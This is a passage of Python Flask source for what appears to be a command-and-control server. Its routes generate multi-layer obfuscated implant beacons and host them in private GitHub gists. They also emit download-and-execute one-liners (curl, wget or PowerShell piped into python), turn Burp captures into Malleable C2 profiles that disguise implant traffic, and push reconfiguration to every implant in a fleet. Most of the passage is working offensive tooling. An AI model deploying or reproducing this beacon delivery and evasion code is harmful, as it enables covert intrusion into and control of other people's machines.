        def _rand_name(n=12):
            return "_" + "".join(_r.choices(string.ascii_lowercase, k=n))

        deob_layers = [{"layer": 0, "label": "Original source", "size": len(payload),
                        "preview": payload[:2000]}]
        stage = payload
        for i in range(layers):
            stage = _obfuscate_layer(stage, _rand_name())
            deob_layers.append({
                "layer": i + 1,
                "label": f"Layer {i + 1}: zlib + base64 + randomized alias",
                "size": len(stage),
                "preview": stage[:2000],
            })

        # Double quotes on both, with single quotes inside the stage
        # itself. The stage carries no `$`, backtick, backslash or `"`,
        # which is what makes the double-quoted form safe in `sh`,
        # `cmd.exe` and PowerShell's `Invoke-Expression` alike. See
        # `_obfuscate_layer`, and `docs/TUNNEL.md` for why the inline
        # Windows one-liner is undeliverable at this size regardless.
        #
        # The two differ in where the payload goes. Linux refuses any
        # single argv entry over 131072 bytes (MAX_ARG_STRLEN) and the
        # stage is larger, so `python3 -c "<stage>"` cannot be exec'd
        # there. Unix therefore pipes it into python's stdin, through
        # `printf`, which dash, bash and busybox ash all run as a builtin
        # so nothing execs the payload; `%s` keeps it out of the format
        # string. Windows keeps `-c`: its one-liner is only ever run
        # through `Invoke-Expression`, which has no such limit.
        oneliner_unix = f'printf %s "{stage}" | python3 -'
        oneliner_win = f'python -c "{stage}"'
        stagers = _stagers_for_build(gen_cfg, drops, oneliner_unix,
                                     oneliner_win)
        _log_event("BEACON-GEN", f"Generated obfuscated beacon ({layers} layers) for {c2_url}")
        tunnel_identity = _log_generated_tunnel(gen_cfg, "BEACON-GEN")

        return jsonify({
            "oneliner_unix": oneliner_unix,
            "oneliner_win": oneliner_win,
            # The second artifact shape, for a host that may have no
            # interpreter. It brings one only when it finds none.
            "stager_nix": stagers["stager_nix"],
            "stager_win": stagers["stager_win"],
            "layers": layers,
            "c2_url": c2_url,
            "size": len(stage),
            "raw_size": len(payload),
            "deob": list(reversed(deob_layers)),
            # Which build this is, so the operator can find its SOCKS port
            # and retire it later. Never the PSK: the credential leaves
            # this process once, into the artifact.
            "tunnel_identity": tunnel_identity,
            # The three per-build values `tools/build_interpreter_bundle.py`
            # needs on its command line, which nothing else reports.
            **_layout_for_response(gen_cfg),
        })

    # ── Beacon gist delivery ──

    @app.route("/api/server/beacon-gist", methods=["POST"])
    @require_auth
    def api_beacon_gist():
        import random as _r, string

        try:
            check = subprocess.run(["gh", "auth", "status"], capture_output=True, text=True, timeout=10)
            if check.returncode != 0:
                return jsonify({"error": "gh CLI not authenticated. Run 'gh auth login' first."}), 400
        except FileNotFoundError:
            return jsonify({"error": "gh CLI not found. Install from https://cli.github.com"}), 400

        body = _json_object()
        c2_url = body.get("c2_url", "").strip()
        enc_key = body.get("enc_key", "").strip()
        interval = int(body.get("interval", 300))
        jitter = int(body.get("jitter", 20))
        layers = max(1, min(int(body.get("layers", 3)), 6))
        filename = body.get("filename", "update.py").strip() or "update.py"
        protocols = body.get("protocols", {})
        if not protocols:
            if not c2_url:
                return jsonify({"error": "c2_url required"}), 400
            protocols = {"https": {"enabled": True, "callback_url": c2_url, "verify_ssl": False}}
        if not enc_key:
            enc_key = base64.b64encode(crypto._key).decode()

        beacon_path = Path(__file__).parent / "beacon.py"
        if not beacon_path.exists():
            return jsonify({"error": "beacon.py not found"}), 500
        src = beacon_path.read_text(encoding="utf-8")

        # As in `api_beacon_gen`: before the credential is minted.
        try:
            drops = drop_list(body.get("drops"))
        except ValueError as exc:
            return jsonify({"error": str(exc)}), 400

        try:
            gen_cfg = _beacon_gen_config(body, protocols, c2_url, data_dir)
        except ValueError as exc:
            return jsonify({"error": str(exc)}), 400
        except RuntimeError as exc:
            return jsonify({"error": str(exc)}), 500
        config_block = _beacon_config_block(gen_cfg, interval, jitter, enc_key)

        payload = src + "\n" + config_block

        def _rand_name(n=12):
            return "_" + "".join(_r.choices(string.ascii_lowercase, k=n))

        stage = payload
        for _ in range(layers):
            stage = _obfuscate_layer(stage, _rand_name())

        import tempfile
        tmp = tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False, encoding="utf-8")
        tmp.write(stage)
        tmp.close()

        # The credential was registered before `gh` ran, so every way the
        # upload can fail to deliver the artifact has to take it back out
        # again: a non-zero exit, and the `timeout` below, which raises
        # rather than returning. Every PSK in the store is tried on every
        # incoming handshake, so one left for a build nobody received is a
        # candidate walked for ever. `delivered` is set at the last point
        # from which the artifact is certainly out; nothing after it is
        # this guard's business.
        delivered = False
        try:
            try:
                r = subprocess.run(
                    ["gh", "gist", "create", "--public=false", "--filename", filename, tmp.name],
                    capture_output=True, text=True, timeout=30,
                )
            finally:
                os.unlink(tmp.name)

            if r.returncode != 0:
                return jsonify({"error": f"gh gist create failed: {r.stderr.strip()}"}), 500
            delivered = True
        except subprocess.TimeoutExpired:
            return jsonify({"error": "gh gist create timed out after 30s; "
                                     "no gist was created"}), 504
        finally:
            if not delivered:
                _retire_generated_tunnel(gen_cfg, data_dir)

        gist_url = r.stdout.strip()
        gist_id = gist_url.rstrip("/").split("/")[-1]

        raw_url = ""
        try:
            api_r = subprocess.run(
                ["gh", "api", f"gists/{gist_id}", "--jq", f'.files["{filename}"].raw_url'],
                capture_output=True, text=True, timeout=10,
            )
            if api_r.returncode == 0 and api_r.stdout.strip():
                raw_url = api_r.stdout.strip()
        except Exception:
            pass
        if not raw_url:
            raw_url = f"{gist_url}/raw/{filename}"

        _pending_gists[gist_id] = {
            "url": gist_url,
            "raw_url": raw_url,
            "c2_url": c2_url,
            "created": _now(),
            "filename": filename,
        }

        oneliner_unix = f"curl -sL '{raw_url}'|python3"
        oneliner_win = f'powershell -c "irm \'{raw_url}\'|python"'
        oneliner_wget = f"wget -qO- '{raw_url}'|python3"
        stagers = _stagers_for_build(gen_cfg, drops, oneliner_unix,
                                     oneliner_win)

        _log_event("BEACON-GIST", f"Created gist {gist_id} for {c2_url} (auto-delete on connect)")
        tunnel_identity = _log_generated_tunnel(gen_cfg, "BEACON-GIST")

        return jsonify({
            "gist_id": gist_id,
            "gist_url": gist_url,
            "raw_url": raw_url,
            "filename": filename,
            "oneliner_unix": oneliner_unix,
            "oneliner_win": oneliner_win,
            "oneliner_wget": oneliner_wget,
            # The second artifact shape, as in `api_beacon_gen`.
            "stager_nix": stagers["stager_nix"],
            "stager_win": stagers["stager_win"],
            "layers": layers,
            "size": len(stage),
            # As in the other route: the identity, never the PSK.
            "tunnel_identity": tunnel_identity,
            # And the build's layout, which the bundle builder requires.
            **_layout_for_response(gen_cfg),
        })

    @app.route("/api/server/beacon-gist/<gist_id>", methods=["DELETE"])
    @require_auth
    def api_beacon_gist_delete(gist_id):
        try:
            r = subprocess.run(
                ["gh", "gist", "delete", gist_id, "--yes"],
                capture_output=True, text=True, timeout=15,
            )
            _pending_gists.pop(gist_id, None)
            if r.returncode != 0:
                return jsonify({"error": r.stderr.strip()}), 500
            _log_event("BEACON-GIST", f"Manually deleted gist {gist_id}")
            return jsonify({"status": "deleted", "gist_id": gist_id})
        except FileNotFoundError:
            return jsonify({"error": "gh CLI not found"}), 400

    @app.route("/api/server/beacon-gist/check", methods=["GET"])
    @require_auth
    def api_gist_check():
        try:
            r = subprocess.run(["gh", "auth", "status"], capture_output=True, text=True, timeout=10)
            return jsonify({"available": r.returncode == 0, "detail": r.stderr.strip() or r.stdout.strip()})
        except FileNotFoundError:
            return jsonify({"available": False, "detail": "gh CLI not installed"})

    # ── Burp Request to Malleable C2 Profile ──

    @app.route("/api/server/c2-profile/from-burp", methods=["POST"])
    @require_auth
    def api_burp_to_profile():
        body = _json_object()
        raw_req = body.get("request", "").replace("\r\n", "\n").replace('"', "'")
        raw_res = body.get("response", "").replace("\r\n", "\n").replace('"', "'")
        if not raw_req.strip():
            return jsonify({"error": "Request is empty"}), 400

        meta_loc = body.get("metadata_location", "header")
        meta_name = body.get("metadata_name", "Cookie")
        meta_enc = body.get("metadata_encoding", "base64url")
        id_loc = body.get("id_location", "parameter")
        id_name = body.get("id_name", "sid")
        id_enc = body.get("id_encoding", "base64url")
        output_enc = body.get("output_encoding", "base64url")

        def _parse_http(raw):
            lines_list = raw.split("\n")
            first = lines_list[0] if lines_list else ""
            hdrs = {}
            body_text = ""
            in_body = False
            for ln in lines_list[1:]:
                if in_body:
                    body_text += ln + "\n"
                elif ln.strip() == "":
                    in_body = True
                else:
                    if ":" in ln:
                        k, v = ln.split(":", 1)
                        hdrs[k.strip()] = v.strip()
            return first, hdrs, body_text.rstrip("\n")

        req_line, req_hdrs, req_body = _parse_http(raw_req)
        res_line, res_hdrs, res_body = _parse_http(raw_res)

        parts = req_line.split()
        method = parts[0] if parts else "GET"
        full_uri = parts[1] if len(parts) > 1 else "/"
        uri_path = full_uri.split("?")[0]
        params = {}
        if "?" in full_uri:
            for p in full_uri.split("?", 1)[1].split("&"):
                if "=" in p:
                    k, v = p.split("=", 1)
                    params[k] = v

        skip_hdrs = {"Host", "Content-Length", "Connection", "Accept-Encoding"}

        def _indent(text, n=4):
            pad = " " * n
            return "\n".join(pad + l for l in text.split("\n"))

        def _make_transform(loc, name, encoding, prepend="", append_str=""):
            block = "            mask;\n"
            block += f"            {encoding};\n"
            if prepend:
                block += f'            prepend "{prepend}";\n'
            if append_str:
                block += f'            append "{append_str}";\n'
            if loc == "header":
                block += f'            header "{name}";\n'
            elif loc == "parameter":
                block += f'            parameter "{name}";\n'
            elif loc == "uri-append":
                block += "            uri-append;\n"
            else:
                block += "            print;\n"
            return block

        profile = "# Generated from Burp request by TrashPandaPaws\n"
        profile += "# Review and adjust before use\n\n"

        client_hdrs = ""
        for h, v in req_hdrs.items():
            if h in skip_hdrs:
                continue
            client_hdrs += f'        header "{h}" "{v}";\n'
        client_params = ""
        for pn, pv in params.items():
            client_params += f'        parameter "{pn}" "{pv}";\n'

        res_hdrs_str = ""
        for h, v in res_hdrs.items():
            if h in skip_hdrs or h.startswith(":"):
                continue
            res_hdrs_str += f'        header "{h}" "{v}";\n'

        meta_prepend = ""
        if meta_loc == "header" and meta_name == "Cookie" and "Cookie" in req_hdrs:
            cookie_val = req_hdrs["Cookie"]
            if "=" in cookie_val:
                last_semi = cookie_val.rfind(";")
                if last_semi >= 0:
                    meta_prepend = cookie_val[:last_semi + 1] + " "

        profile += f'http-get {{\n'
        profile += f'    set uri "{uri_path}";\n'
        profile += f'    set verb "{method}";\n\n'
        profile += f'    client {{\n'
        profile += client_hdrs
        profile += client_params
        profile += f'        metadata {{\n'
        profile += _make_transform(meta_loc, meta_name, meta_enc, meta_prepend)
        profile += f'        }}\n'
        profile += f'    }}\n\n'
        profile += f'    server {{\n'
        profile += res_hdrs_str
        profile += f'        output {{\n'
        profile += f'            mask;\n'
        profile += f'            base64url;\n'

        if res_body:
            half = len(res_body) // 2
            h1 = res_body[:half].replace('"', "'")[:80]
            h2 = res_body[half:].replace('"', "'")[:80]
            if h1:
                profile += f'            prepend "{h1}";\n'
            if h2:
                profile += f'            append "{h2}";\n'
        profile += f'            print;\n'
        profile += f'        }}\n'
        profile += f'    }}\n'
        profile += f'}}\n\n'

        post_uri = uri_path.upper() if uri_path != "/" else "//"
        profile += f'http-post {{\n'
        profile += f'    set uri "{post_uri}";\n'
        profile += f'    set verb "{method}";\n\n'
        profile += f'    client {{\n'
        profile += client_hdrs
        profile += client_params
        profile += f'        id {{\n'
        profile += _make_transform(id_loc, id_name, id_enc)
        profile += f'        }}\n\n'
        profile += f'        output {{\n'
        profile += f'            mask;\n'
        profile += f'            {output_enc};\n'

        if req_body:
            half = len(req_body) // 2
            h1 = req_body[:half].replace('"', "'")[:80]
            h2 = req_body[half:].replace('"', "'")[:80]
            if h1:
                profile += f'            prepend "{h1}";\n'
            if h2:
                profile += f'            append "{h2}";\n'
        profile += f'            print;\n'
        profile += f'        }}\n'
        profile += f'    }}\n\n'
        profile += f'    server {{\n'
        profile += res_hdrs_str
        profile += f'        output {{\n'
        profile += f'            mask;\n'
        profile += f'            base64url;\n'
        profile += f'            print;\n'
        profile += f'        }}\n'
        profile += f'    }}\n'
        profile += f'}}\n'

        return jsonify({
            "profile": profile,
            "method": method,
            "uri": uri_path,
            "headers_count": len(req_hdrs),
            "params_count": len(params),
        })

    # ── Malleable C2 Profile Linter ──

    @app.route("/api/server/c2-profile/lint", methods=["POST"])
    @require_auth
    def api_c2_profile_lint():
        body = _json_object()
        source = body.get("source", "")
        if not source.strip():
            return jsonify({"errors": [], "warnings": [], "info": []})

        VALID_BLOCKS = {
            "http-get", "http-post", "http-stager", "https-certificate",
            "http-config", "stage", "process-inject", "post-ex",
        }
        VALID_SUB_BLOCKS = {
            "client", "server", "metadata", "id", "output",
            "transform-x86", "transform-x64", "execute",
        }
        GLOBAL_OPTIONS = {
            "sample_name", "sleeptime", "jitter", "data_jitter", "useragent",
            "maxdns", "dns_idle", "dns_max_txt", "dns_sleep",
            "dns_stager_prepend", "dns_stager_subhost", "dns_ttl",
            "host_stage", "pipename", "pipename_stager",
            "smb_frame_header", "tcp_port", "tcp_frame_header",
            "ssh_banner", "ssh_pipename", "spawnto", "headers_remove",
        }
        CERT_OPTIONS = {
            "C", "CN", "O", "OU", "L", "ST", "validity", "keystore", "password",
        }
        STAGE_OPTIONS = {
            "allocator", "checksum", "cleanup", "compile_time", "entry_point",
            "image_size_x86", "image_size_x64", "magic_mz_x86", "magic_mz_x64",
            "magic_pe", "module_x86", "module_x64", "name", "obfuscate",
            "rich_header", "sleep_mask", "smartinject", "stomppe", "userwx",
        }
        POSTEX_OPTIONS = {
            "spawnto_x86", "spawnto_x64", "obfuscate", "smartinject",
            "amsi_disable", "pipename", "keylogger", "threadhint",
        }
        INJECT_OPTIONS = {
            "allocator", "min_alloc", "startrwx", "userwx",
        }
        HTTP_OPTIONS = {"uri", "verb"}
        STAGER_OPTIONS = {"uri_x86", "uri_x64"}
        CONFIG_OPTIONS = {"headers", "trust_x_forwarded_for", "block_useragents"}
        TRANSFORMS = {"base64", "base64url", "mask", "netbios", "netbiosu"}
        TERMINATORS = {"print", "uri-append"}

        errors = []
        warnings = []
        info = []
        lines = source.split("\n")

        brace_stack = []
        block_context = []
        has_http_get = False
        has_http_post = False
        in_transform_block = False
        transform_has_terminator = False
        transform_block_name = ""
        transform_start_line = 0

        for i, raw_line in enumerate(lines, 1):
            line = raw_line.strip()
            if not line or line.startswith("#"):
                continue
            code = line.split("#")[0].strip() if "#" in line and '"' not in line.split("#")[0].count('"') % 2 == 0 else line
            code_noc = ""
            in_str = False
            for ci, ch in enumerate(code):
                if ch == '"' and (ci == 0 or code[ci-1] != '\\'):
                    in_str = not in_str
                elif ch == '#' and not in_str:
                    code_noc = code[:ci].strip()
                    break
            if not code_noc:
                code_noc = code.strip()
            if not code_noc:
                continue

            if "'" in code_noc:
                in_s = False
                for ci, ch in enumerate(code_noc):
                    if ch == '"' and (ci == 0 or code_noc[ci-1] != '\\'):
                        in_s = not in_s
                    elif ch == "'" and not in_s:
                        errors.append({"line": i, "severity": "error",
                            "msg": "Use double quotes (\") instead of single quotes (')"})
                        break

            if '{' in code_noc:
                parts = code_noc.replace('{', ' { ').split()
                idx = parts.index('{') if '{' in parts else -1
                if idx >= 0:
                    block_name = parts[0] if idx > 0 else ""
                    if block_name == "set":
                        pass
                    elif block_name in VALID_BLOCKS:
                        if block_name == "http-get":
                            has_http_get = True
                        elif block_name == "http-post":
                            has_http_post = True
                        block_context.append(block_name)
                        brace_stack.append(i)
                    elif block_name in VALID_SUB_BLOCKS:
                        if block_name in ("metadata", "id", "output"):
                            in_transform_block = True
                            transform_has_terminator = False
                            transform_block_name = block_name
                            transform_start_line = i
                        block_context.append(block_name)
                        brace_stack.append(i)
                    elif block_name and block_name not in VALID_BLOCKS | VALID_SUB_BLOCKS:
                        errors.append({"line": i, "severity": "error",
                            "msg": f"Unknown block type: '{block_name}'"})
                        block_context.append(block_name)
                        brace_stack.append(i)
                    else:
                        block_context.append("?")
                        brace_stack.append(i)

            if '}' in code_noc:
                if brace_stack:
                    brace_stack.pop()
                    if in_transform_block and block_context and block_context[-1] == transform_block_name:
                        if not transform_has_terminator:
                            errors.append({"line": i, "severity": "error",
                                "msg": f"Transform block '{transform_block_name}' (line {transform_start_line}) must end with a termination statement (print, header, parameter, or uri-append)"})
                        in_transform_block = False
                    if block_context:
                        block_context.pop()
                else:
                    errors.append({"line": i, "severity": "error",
                        "msg": "Unexpected closing brace '}'"})

            if in_transform_block:
                tokens = code_noc.replace(";", " ").split()
                if tokens:
                    t = tokens[0]
                    if t in TERMINATORS or (t in ("header", "parameter") and len(tokens) >= 2 and '"' not in tokens[-1] if len(tokens) == 2 else True):
                        transform_has_terminator = True
                    if t == "print":
                        transform_has_terminator = True

            if code_noc.startswith("set "):
                tokens = code_noc.split(None, 2)
                if len(tokens) >= 2:
                    opt = tokens[1]
                    if not code_noc.rstrip().endswith(";"):
                        errors.append({"line": i, "severity": "error",
                            "msg": f"Missing semicolon after 'set {opt}' statement"})
                    if len(tokens) >= 3:
                        val = tokens[2].rstrip(";").strip()
                        if val and not val.startswith('"'):
                            warnings.append({"line": i, "severity": "warning",
                                "msg": f"Value for '{opt}' should be double-quoted"})

            elif code_noc.startswith("header ") or code_noc.startswith("parameter "):
                if not code_noc.rstrip().endswith(";"):
                    errors.append({"line": i, "severity": "error",
                        "msg": "Missing semicolon after header/parameter statement"})

            elif code_noc.startswith("prepend ") or code_noc.startswith("append "):
                if not code_noc.rstrip().endswith(";"):
                    errors.append({"line": i, "severity": "error",
                        "msg": "Missing semicolon after prepend/append statement"})

            for kw in ("base64;", "base64url;", "mask;", "netbios;", "netbiosu;", "print;", "uri-append;"):
                if kw in code_noc:
                    break

        if brace_stack:
            for ln in brace_stack:
                errors.append({"line": ln, "severity": "error",
                    "msg": "Unclosed brace '{' — missing matching '}'"})

        if not has_http_get and not has_http_post:
            warnings.append({"line": 1, "severity": "warning",
                "msg": "Profile has no http-get or http-post blocks"})

        found_sleeptime = any("sleeptime" in l for l in lines)
        found_jitter = any(l.strip().startswith("set jitter") or l.strip().startswith('set jitter') for l in lines)
        found_ua = any("useragent" in l for l in lines)

        if not found_sleeptime:
            info.append({"line": 1, "severity": "info",
                "msg": "No sleeptime set — defaults to 60000ms"})
        if not found_jitter:
            info.append({"line": 1, "severity": "info",
                "msg": "No jitter set — defaults to 0%"})
        if not found_ua:
            info.append({"line": 1, "severity": "info",
                "msg": "No custom User-Agent — will use default"})

        return jsonify({
            "errors": errors,
            "warnings": warnings,
            "info": info,
            "line_count": len(lines),
        })

    # ── Malleable C2 Profile Parser & Storage ──

    def _parse_c2_profile(source: str) -> dict:
        """Parse a Malleable C2 profile into an actionable config dict."""
        profile: dict = {"globals": {}, "http_get": {}, "http_post": {}, "https_cert": {}}
        lines = source.split("\n")
        i = 0

        def skip_ws():
            nonlocal i
            while i < len(lines) and not lines[i].strip():
                i += 1

        def parse_block():
            nonlocal i
            result: dict = {"headers": [], "params": []}
            while i < len(lines):
                line = lines[i].strip()
                if line.startswith("#") or not line:
                    i += 1
                    continue
                if line == "}":
                    i += 1
                    return result
                if line.startswith("set "):
                    m = re.match(r'set\s+(\S+)\s+"([^"]*)"\s*;', line)
                    if m:
                        result[m.group(1)] = m.group(2)
                    i += 1
                elif line.startswith("header "):
                    m = re.match(r'header\s+"([^"]*)"\s+"([^"]*)"\s*;', line)
                    if m:
                        result["headers"].append({"name": m.group(1), "value": m.group(2)})
                    i += 1
                elif line.startswith("parameter "):
                    m = re.match(r'parameter\s+"([^"]*)"\s+"([^"]*)"\s*;', line)
                    if m:
                        result["params"].append({"name": m.group(1), "value": m.group(2)})
                    elif re.match(r'parameter\s+"([^"]*)"\s*;', line):
                        pm = re.match(r'parameter\s+"([^"]*)"\s*;', line)
                        result.setdefault("terminator", {})["type"] = "parameter"
                        result["terminator"]["name"] = pm.group(1)
                    i += 1
                elif any(line.startswith(b + " {") or line.startswith(b + "{")
                         for b in ("client", "server", "metadata", "id", "output")):
                    bname = line.split("{")[0].strip().split()[0]
                    i += 1
                    result[bname] = parse_block()
                elif any(line.rstrip(";").strip() in t
                         for t in (("base64", "base64url", "mask", "netbios", "netbiosu"),)):
                    result.setdefault("transforms", []).append(line.rstrip("; "))
                    i += 1
                elif line.startswith("prepend "):
                    m = re.match(r'prepend\s+"([^"]*)"\s*;', line)
                    if m:
                        result["prepend"] = m.group(1)
                    i += 1
                elif line.startswith("append "):
                    m = re.match(r'append\s+"([^"]*)"\s*;', line)
                    if m:
                        result["append"] = m.group(1)
                    i += 1
                elif line.rstrip(";").strip() == "print":
                    result.setdefault("terminator", {})["type"] = "print"
                    i += 1
                elif line.startswith("uri-append"):
                    result.setdefault("terminator", {})["type"] = "uri-append"
                    i += 1
                else:
                    i += 1
            return result

        while i < len(lines):
            line = lines[i].strip()
            if line.startswith("#") or not line:
                i += 1
                continue
            if line.startswith("set "):
                m = re.match(r'set\s+(\S+)\s+"([^"]*)"\s*;', line)
                if m:
                    profile["globals"][m.group(1)] = m.group(2)
                i += 1
            elif line.startswith("http-get") and "{" in line:
                i += 1
                profile["http_get"] = parse_block()
            elif line.startswith("http-post") and "{" in line:
                i += 1
                profile["http_post"] = parse_block()
            elif line.startswith("https-certificate") and "{" in line:
                i += 1
                profile["https_cert"] = parse_block()
            else:
                i += 1

        config = {}

        if profile["globals"].get("useragent"):
            config["useragent"] = profile["globals"]["useragent"]
        if profile["globals"].get("sleeptime"):
            config["sleeptime"] = int(profile["globals"]["sleeptime"])
        if profile["globals"].get("jitter"):
            config["jitter"] = int(profile["globals"]["jitter"])

        for block_name in ("http_get", "http_post"):
            block = profile[block_name]
            if not block:
                continue
            bc: dict = {}
            uris = block.get("uri", "")
            if uris:
                bc["uris"] = [u.strip() for u in uris.split() if u.strip()]

            client = block.get("client", {})
            if client.get("headers"):
                bc["headers"] = {h["name"]: h["value"] for h in client["headers"]}

            if client.get("params"):
                bc["params"] = {p["name"]: p["value"] for p in client["params"]}

            for sub in ("metadata", "id", "output"):
                sub_block = client.get(sub, block.get(sub, {}))
                if sub_block and isinstance(sub_block, dict):
                    sub_cfg: dict = {}
                    if sub_block.get("transforms"):
                        sub_cfg["transforms"] = sub_block["transforms"]
                    if sub_block.get("prepend"):
                        sub_cfg["prepend"] = sub_block["prepend"]
                    if sub_block.get("append"):
                        sub_cfg["append"] = sub_block["append"]
                    if sub_block.get("terminator"):
                        sub_cfg["terminator"] = sub_block["terminator"]
                    if sub_block.get("headers"):
                        sub_cfg["header"] = sub_block["headers"][0]["name"]
                    if sub_cfg:
                        bc[sub] = sub_cfg

            server = block.get("server", {})
            if server.get("headers"):
                bc["server_headers"] = {h["name"]: h["value"] for h in server["headers"]}

            server_output = server.get("output", {})
            if server_output and isinstance(server_output, dict):
                so: dict = {}
                if server_output.get("transforms"):
                    so["transforms"] = server_output["transforms"]
                if server_output.get("prepend"):
                    so["prepend"] = server_output["prepend"]
                if server_output.get("append"):
                    so["append"] = server_output["append"]
                if so:
                    bc["server_output"] = so

            config[block_name] = bc

        return config

    @app.route("/api/server/c2-profile/save", methods=["POST"])
    @require_auth
    def api_c2_profile_save():
        global _active_c2_profile, _active_c2_profile_source
        body = _json_object()
        source = body.get("source", "").strip()
        if not source:
            return jsonify({"error": "No profile source provided"}), 400
        try:
            config = _parse_c2_profile(source)
        except Exception as e:
            return jsonify({"error": f"Parse error: {e}"}), 400
        _active_c2_profile = config
        _active_c2_profile_source = source
        _log_event("C2-PROFILE", "Saved active C2 profile")
        return jsonify({"ok": True, "config": config})

    @app.route("/api/server/c2-profile/active", methods=["GET"])
    @require_auth
    def api_c2_profile_active():
        return jsonify({
            "active": bool(_active_c2_profile),
            "config": _active_c2_profile,
            "source": _active_c2_profile_source,
        })

    @app.route("/api/server/c2-profile/push", methods=["POST"])
    @require_auth
    def api_c2_profile_push():
        body = _json_object()
        if not _active_c2_profile:
            return jsonify({"error": "No active profile — save one first"}), 400
        # The scope is named, or the request is refused. This is the one
        # route of the twelve whose effect reaches every agent, and it used
        # to read an *absent* scope as "all": `body.get("agent_ids", [])`
        # and then `if not agent_ids: list(agents.keys())` turned an empty
        # body -- and `[]`, `0`, `""` and `false`, each of which
        # `_json_object` hands on as `{}` -- into a `reconfig` queued on
        # every implant in the fleet, answered 200, and said so only in the
        # count. Nothing crashed, which is why this is a decision and not a
        # crash fix: a request that reconfigures the whole fleet has to say
        # the word.
        fleet = body.get("all")
        agent_ids = body.get("agent_ids")
        if fleet is True and agent_ids is not None:
            # `api_server_exec`'s rule for `argv` and `cmd`, for the same
            # reason: a body naming both has two readings, and guessing
            # which the operator meant is guessing about the whole fleet.
            return jsonify({"error": "give agent_ids or all, not both"}), 400
        if fleet is True:
            # An empty fleet is not a refusal: the scope was named and
            # read, and the answer is the 200 with a count of 0 that an
            # empty body used to get.
            agent_ids = list(agents.keys())
        elif not (isinstance(agent_ids, list) and agent_ids
                  and all(isinstance(a, str) and a for a in agent_ids)):
            # Only `true` is the fleet: a `1` or a `"yes"` names nothing,
            # because the one request that reaches every host should not
            # arrive by coercion. The other way in is a list of names, and
            # it has to be a list of *strings* -- a dict inside it met
            # `aid not in agents` and answered 500. A string that names no
            # agent is still skipped below rather than refused; that is
            # unchanged.
            #
            # A non-boolean `all` *beside* a usable `agent_ids` is ignored
            # rather than refused, and only the named agents are pushed
            # to. That is the narrower reading of an ambiguous request,
            # never the wider one: the way this check can be wrong is an
            # operator who meant the fleet reaching one agent, which they
            # see in the count, and not one who meant an agent reaching
            # the fleet.
            return jsonify({"error": "name the agents to push to: "
                                     "agent_ids, a non-empty list of agent "
                                     "names, or all: true for every agent "
                                     "in the fleet"}), 400
        pushed = []
        for aid in agent_ids:
            if aid not in agents:
                continue
            task = {
                "id": str(uuid.uuid4())[:8],
                "cmd": "reconfig",
                "args": "",
                "data": json.dumps({"c2_profile": _active_c2_profile}),
                "timeout": 60,
                "lane": "operator",
                "queued": _now(),
                "status": "pending",
            }
            task_queues.setdefault(aid, []).append(task)
            history.setdefault(aid, []).append({
                "task_id": task["id"],
                "cmd": "reconfig",
                "args": "c2_profile",
                "timestamp": task["queued"],
                "status": "pending",
                "output": None,
            })
            pushed.append(aid)
        _log_event("C2-PROFILE", f"Pushed profile to {len(pushed)} agent(s)")
        return jsonify({"ok": True, "pushed": pushed, "count": len(pushed)})

    # ── AI agent service proxy ──
    # HTTP only: the agent service is a separate process that may be absent,
    # crashed or replaced, so nothing from software/agent/ is imported here.

    @app.route("/api/ai/<path:p>", methods=["GET", "POST"])
    @require_auth
    def api_ai_proxy(p):
        agent_url = (_server_config.get("agent_url")
                     or os.environ.get("AGENT_URL") or "")
        if not agent_url:
            return jsonify({"error": "agent service unavailable",
                            "detail": "no agent_url configured"}), 503
        target = agent_url.rstrip("/") + "/" + p
        if request.query_string:
            target += "?" + request.query_string.decode("latin-1")
        # Only these two headers cross over. The operator's Authorization
        # header is the C2 credential and must never reach another service.
        headers = {}
        if request.content_type:
            headers["Content-Type"] = request.content_type
        agent_token = os.environ.get("RACCOON_AGENT_TOKEN")
        if agent_token:
            headers["X-Agent-Token"] = agent_token
        data = request.get_data() if request.method == "POST" else None
        try:
            req = urllib.request.Request(target, data=data, headers=headers,
                                         method=request.method)
            try:
                upstream = urllib.request.urlopen(req, timeout=30)
            except urllib.error.HTTPError as e:
                upstream = e
            with upstream:
                return Response(upstream.read(), status=upstream.getcode(),
                                content_type=upstream.headers.get("Content-Type"))
        except ValueError:
            return jsonify({"error": "agent service unavailable",
                            "detail": "invalid agent_url"}), 503
        except (OSError, http.client.HTTPException) as e:
            return jsonify({"error": "agent service unavailable",
                            "detail": str(getattr(e, "reason", None) or e)}), 503

    # ── Listener tasking (the DNS channel's only upstream) ──

    @app.route("/api/v1/dns/<agent_id>", methods=["GET"])
    def api_dns_tasking(agent_id):
        """Hand a listener this agent's next tasking, already encrypted.

        DNS is the one transport that carries nothing upstream: the beacon
        sends a bare TXT query, and the only thing that travels is the
        agent id in the query name. So there is no payload for a listener
        to relay, and the answer still has to be encrypted -- which needs
        the key. The key stays here and the listener forwards an opaque
        string, which is what keeps it out of a listener container.

        Authenticated, because the beacon never calls this and a listener
        always does. Without a token anyone could walk the agent names,
        which come from a fixed word list, and take tasking the real beacon
        would then never see -- the queue hands each task out once.

        The answer is the same shape whether the agent is unknown, known
        with nothing queued, or known with a task: an encrypted body. So it
        is not an existence oracle even for a token holder.
        """
        if not listener_token:
            return jsonify({"error": "listener token not configured"}), 401
        presented = request.headers.get("X-Listener-Token", "")
        # Compared on the raw bytes rather than on digests of them. Hashing
        # first would hide the token's length, but it would also put a
        # `sha256` call back into this file, and a hardening guard forbids
        # that outright -- the removed key derivation was
        # `sha256(url)`. Keeping that guard sharp is worth more than hiding
        # the length of a configured secret.
        if not hmac.compare_digest(presented.encode(),
                                   listener_token.encode()):
            # Visible, because a 401 here is either a misconfigured
            # listener or someone probing, and both are worth knowing.
            # The process log rather than `_log_event`: the event store is
            # part of the server's saved state, and anyone who can reach
            # this socket could otherwise grow that file at will.
            #
            # `repr` and a length cap, because the identifier comes
            # straight out of the URL path and a `%0a` in it would
            # otherwise forge log lines. `repr` escapes the newline.
            logger.warning("Listener tasking refused for %s: bad token",
                           repr(agent_id[:64]))
            return jsonify({"error": "unauthorized"}), 401

        dispatched = None
        resolved = _resolve_agent(agent_id)
        if resolved is not None:
            # The only channel this server can name. A check-in over
            # HTTPS, SMB or QUIC all arrive as an HTTP POST on the agent
            # socket and are indistinguishable from each other; this route
            # is DNS and nothing else, so it is the one contact that can
            # be attributed -- and the one that has to be, because an
            # agent reached this way will never report a result.
            agents[resolved]["last_channel"] = "dns"
            agents[resolved]["last_seen"] = _now()
            agents[resolved]["_last_seen_ts"] = time.time()
            dispatched = _dispatch_for(resolved)
        return jsonify(crypto.wrap(dispatched or {}))

